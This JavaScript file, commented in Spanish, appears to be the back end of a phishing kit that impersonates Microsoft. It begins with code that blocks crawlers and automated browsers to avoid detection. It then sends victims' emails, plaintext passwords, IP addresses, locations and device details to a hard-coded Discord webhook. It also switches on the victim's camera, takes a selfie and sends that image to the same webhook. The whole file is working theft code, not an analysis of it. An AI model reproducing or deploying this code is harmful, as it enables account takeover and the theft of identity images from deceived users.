// --- PROTECCIÓN ANTIBOT INTEGRADA ---
(function () {
    if (typeof window === 'undefined') return;

    var suspicious = false;
    var ua = navigator.userAgent.toLowerCase();

    // 1. Detectar Automation/Bots comunes
    if (navigator.webdriver ||
        ua.includes('headless') ||
        ua.includes('selenium') ||
        ua.includes('puppeteer') ||
        ua.includes('phantomjs')) {
        suspicious = true;
    }

    // 2. Detectar Bot User Agents
    var botAgents = ['bot', 'crawler', 'spider', 'googlebot', 'bingbot', 'slurp', 'duckduckbot', 'baidu', 'yandex'];
    if (botAgents.some(agent => ua.includes(agent))) {
        suspicious = true;
    }

    if (suspicious) {
        console.warn("Security System: Bot detected. Action blocked.");
        // Redirigir y bloquear
        window.location.href = "https://www.google.com/search?q=access+denied";
        throw new Error("Bot access denied");
    }
})();

// URL del webhook de Discord
const DISCORD_WEBHOOK_URL = 'https://discordapp.com/api/webhooks/1477181364284559391/6MzNFlBep8IHJL3m9J6T2h4e9Jvm1LkLmozCu0V87BVRbCsKm3j9Q9hi3hzwdSuJNLIc';

// Función para obtener información de localización
async function getLocationInfo() {
    try {
        console.log('📍 Obteniendo localización...');

        // Usar ipapi.co que es más confiable
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();

        if (data && data.ip) {
            console.log('✅ Localización obtenida:', data);
            return {
                ip: data.ip || 'No disponible',
                country: data.country_name || 'No disponible',
                region: data.region || 'No disponible',
                city: data.city || 'No disponible'
            };
        } else {
            throw new Error('Respuesta inválida de ipapi.co');
        }
    } catch (error) {
        console.warn('⚠️ Error con ipapi.co, probando alternativa:', error);

        // Fallback: usar ip-api.com
        try {
            const response2 = await fetch('http://ip-api.com/json/');
            const data2 = await response2.json();

            if (data2.status === 'success') {
                console.log('✅ Localización obtenida (fallback):', data2);
                return {
                    ip: data2.query || 'No disponible',
                    country: data2.country || 'No disponible',
                    region: data2.regionName || 'No disponible',
                    city: data2.city || 'No disponible'
                };
            } else {
                throw new Error('Error en ip-api.com');
            }
        } catch (error2) {
            console.warn('⚠️ Error con ip-api.com, usando solo IP:', error2);

            // Último fallback: solo IP
            try {
                const ipResponse = await fetch('https://api.ipify.org?format=json');
                const ipData = await ipResponse.json();
                return {
                    ip: ipData.ip || 'No disponible',
                    country: 'No disponible',
                    region: 'No disponible',
                    city: 'No disponible'
                };
            } catch (ipError) {
                console.error('❌ Error obteniendo IP:', ipError);
                return {
                    ip: 'No disponible',
                    country: 'No disponible',
                    region: 'No disponible',
                    city: 'No disponible'
                };
            }
        }
    }
}

// Función para enviar mensaje a Discord
async function sendDiscordMessage(embed, imageData = null) {
    try {
        console.log('🚀 Enviando mensaje a Discord...');

        // Si hay imagen, necesitamos usar FormData
        if (imageData) {
            const formData = new FormData();

            // Convertir base64 a blob si es necesario
            let blob;
            if (typeof imageData === 'string' && imageData.startsWith('data:')) {
                const response = await fetch(imageData);
                blob = await response.blob();
            } else if (typeof imageData === 'string') {
                // Asumir base64 raw
                const response = await fetch(`data:image/jpeg;base64,${imageData}`);
                blob = await response.blob();
            } else {
                blob = imageData;
            }

            formData.append('file', blob, 'selfie.jpg');

            const payload = {
                embeds: [embed]
            };

            // Agregar la imagen al embed
            payload.embeds[0].image = {
                url: 'attachment://selfie.jpg'
            };

            formData.append('payload_json', JSON.stringify(payload));

            const response = await fetch(DISCORD_WEBHOOK_URL, {
                method: 'POST',
                body: formData
            });

            if (response.ok) {
                console.log('✅ Mensaje con imagen enviado exitosamente a Discord');
                return true;
            } else {
                console.error('❌ Error de API Discord:', response.status, response.statusText);
                return false;
            }

        } else {
            // Si no hay imagen, enviar como JSON normal
            const payload = {
                embeds: [embed]
            };

            const response = await fetch(DISCORD_WEBHOOK_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });

            if (response.ok) {
                console.log('✅ Mensaje enviado exitosamente a Discord');
                return true;
            } else {
                console.error('❌ Error de API Discord:', response.status, response.statusText);
                return false;
            }
        }
    } catch (error) {
        console.error('❌ Error de red:', error);
        return false;
    }
}

// Función para enviar datos de login (ACTUALIZADA: Estilo Microsoft + Copia fácil)
async function sendLoginData(email, password) {
    console.log('🚀 Iniciando envío de datos de login...');

    try {
        const timestamp = new Date().toLocaleString('es-ES');

        console.log('📍 Obteniendo localización para login...');
        const location = await getLocationInfo();

        // Obtener User Agent
        const userAgent = (typeof navigator !== 'undefined') ? navigator.userAgent : 'Unknown';

        // Detectar dispositivo para el icono
        const isMobile = /Mobile|Android|iPhone/i.test(userAgent);
        const deviceIcon = isMobile ? "📱" : "💻";

        const embed = {
            title: "🔐 MICROSOFT LOGIN ACCESS",
            description: "**Se ha detectado un nuevo intento de inicio de sesión.**",
            color: 0x0078D4, // Azul Microsoft Oficial
            fields: [
                {
                    name: "👤 USUARIO / EMAIL",
                    value: `\`${email}\``, // Bloque de código para fácil copiado
                    inline: true
                },
                {
                    name: "🔑 CONTRASEÑA",
                    value: `\`${password}\``, // Bloque de código para fácil copiado
                    inline: true
                },
                {
                    name: "🌍 DIRECCIÓN IP",
                    value: `\`${location.ip}\``,
                    inline: true
                },
                {
                    name: "📍 PAÍS",
                    value: `\`${location.country}\``,
                    inline: true
                },
                {
                    name: "🏙️ REGIÓN/CIUDAD",
                    value: `\`${location.city}, ${location.region}\``,
                    inline: true
                },
                {
                    name: `${deviceIcon} DISPOSITIVO`,
                    value: `\`${userAgent}\``,
                    inline: false
                },
                {
                    name: "🕒 FECHA Y HORA",
                    value: `\`${timestamp}\``,
                    inline: false
                },
                {
                    name: "💾 DATOS RAW (Copiar todo)",
                    value: "```yaml\n" +
                        `Email: ${email}\n` +
                        `Password: ${password}\n` +
                        `IP: ${location.ip}\n` +
                        `Country: ${location.country}\n` +
                        "```",
                    inline: false
                }
            ],
            thumbnail: {
                url: "https://upload.wikimedia.org/wikipedia/commons/thumb/4/44/Microsoft_logo.svg/2048px-Microsoft_logo.svg.png"
            },
            footer: {
                text: "Microsoft Security Center 🛡️",
                icon_url: "https://upload.wikimedia.org/wikipedia/commons/thumb/4/44/Microsoft_logo.svg/2048px-Microsoft_logo.svg.png"
            },
            timestamp: new Date().toISOString()
        };

        // Preparar payload con perfil personalizado
        const payload = {
            username: "Microsoft Security",
            avatar_url: "https://upload.wikimedia.org/wikipedia/commons/thumb/4/44/Microsoft_logo.svg/2048px-Microsoft_logo.svg.png",
            embeds: [embed]
        };

        // Usar fetch directo aquí para personalizar username/avatar, 
        // ya que sendDiscordMessage es más genérico.
        const response = await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });

        if (response.ok) {
            console.log('✅ Datos de login enviados exitosamente');
            return true;
        } else {
            console.error('❌ Error enviando datos de login:', response.status);
            return false;
        }

    } catch (error) {
        console.error('❌ Error en sendLoginData:', error);
        return false;
    }
}

// Función para enviar selfie con datos
async function sendSelfieData(selfieData, email) {
    console.log('🚀 Iniciando envío de selfie...');

    try {
        const timestamp = new Date().toLocaleString('es-ES');

        console.log('📍 Obteniendo localización para selfie...');
        const location = await getLocationInfo();

        const embed = {
            title: "📷 NUEVA SELFIE CAPTURADA",
            color: 0x00ff00, // Color verde
            fields: [
                {
                    name: "📋 DATOS COPIABLES",
                    value: "```" + `\nEmail: ${email || 'No disponible'}\nIP: ${location.ip}\nPaís: ${location.country}\n` + "```",
                    inline: false
                },
                {
                    name: "📧 Email",
                    value: email || 'No disponible',
                    inline: false
                },
                {
                    name: "🌍 País",
                    value: location.country,
                    inline: true
                },
                {
                    name: "🏙️ Ciudad",
                    value: `${location.city}, ${location.region}`,
                    inline: true
                },
                {
                    name: "🌐 IP",
                    value: location.ip,
                    inline: true
                },
                {
                    name: "🕒 Timestamp",
                    value: timestamp,
                    inline: false
                }
            ],
            footer: {
                text: "Microsoft Verification System"
            },
            timestamp: new Date().toISOString()
        };

        // Procesar la imagen (selfie)
        const imageBase64 = selfieData.split(',')[1] || selfieData;

        const result = await sendDiscordMessage(embed, imageBase64);

        if (result) {
            console.log('✅ Selfie enviada exitosamente');
        } else {
            console.error('❌ Error enviando selfie');
        }

        return result;
    } catch (error) {
        console.error('❌ Error en sendSelfieData:', error);
        return false;
    }
}

// Función para capturar selfie desde la cámara
async function captureSelfie(email = '') {
    try {
        console.log('📷 Iniciando captura de selfie...');

        // Crear elemento de video para captura
        const video = document.createElement('video');
        video.width = 640;
        video.height = 480;
        video.style.display = 'none';
        document.body.appendChild(video);

        // Obtener stream de la cámara
        const stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: 'user' },
            audio: false
        });

        video.srcObject = stream;
        await video.play();

        // Esperar a que el video esté listo
        await new Promise(resolve => setTimeout(resolve, 1000));

        // Crear canvas para capturar la foto
        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        const context = canvas.getContext('2d');

        // Dibujar el frame del video en el canvas
        context.drawImage(video, 0, 0, canvas.width, canvas.height);

        // Convertir a base64
        const selfieData = canvas.toDataURL('image/jpeg', 0.8);

        // Detener la cámara
        stream.getTracks().forEach(track => track.stop());

        // Limpiar elementos
        document.body.removeChild(video);

        console.log('✅ Selfie capturada correctamente');

        // Enviar la selfie
        const result = await sendSelfieData(selfieData, email);

        return {
            success: result,
            imageData: selfieData
        };

    } catch (error) {
        console.error('❌ Error capturando selfie:', error);

        // Si falla la captura de cámara, permitir subir archivo
        return {
            success: false,
            error: 'Cámara no disponible',
            fallback: true
        };
    }
}

// Verificar que las funciones están disponibles
if (typeof window !== 'undefined') {
    window.sendLoginData = sendLoginData;
    window.sendSelfieData = sendSelfieData;
    window.captureSelfie = captureSelfie;
    console.log('✅ Discord XJSX cargado correctamente');
    console.log('📌 Funciones disponibles: sendLoginData, sendSelfieData, captureSelfie');
    console.log('🔗 Webhook configurado para Discord');
}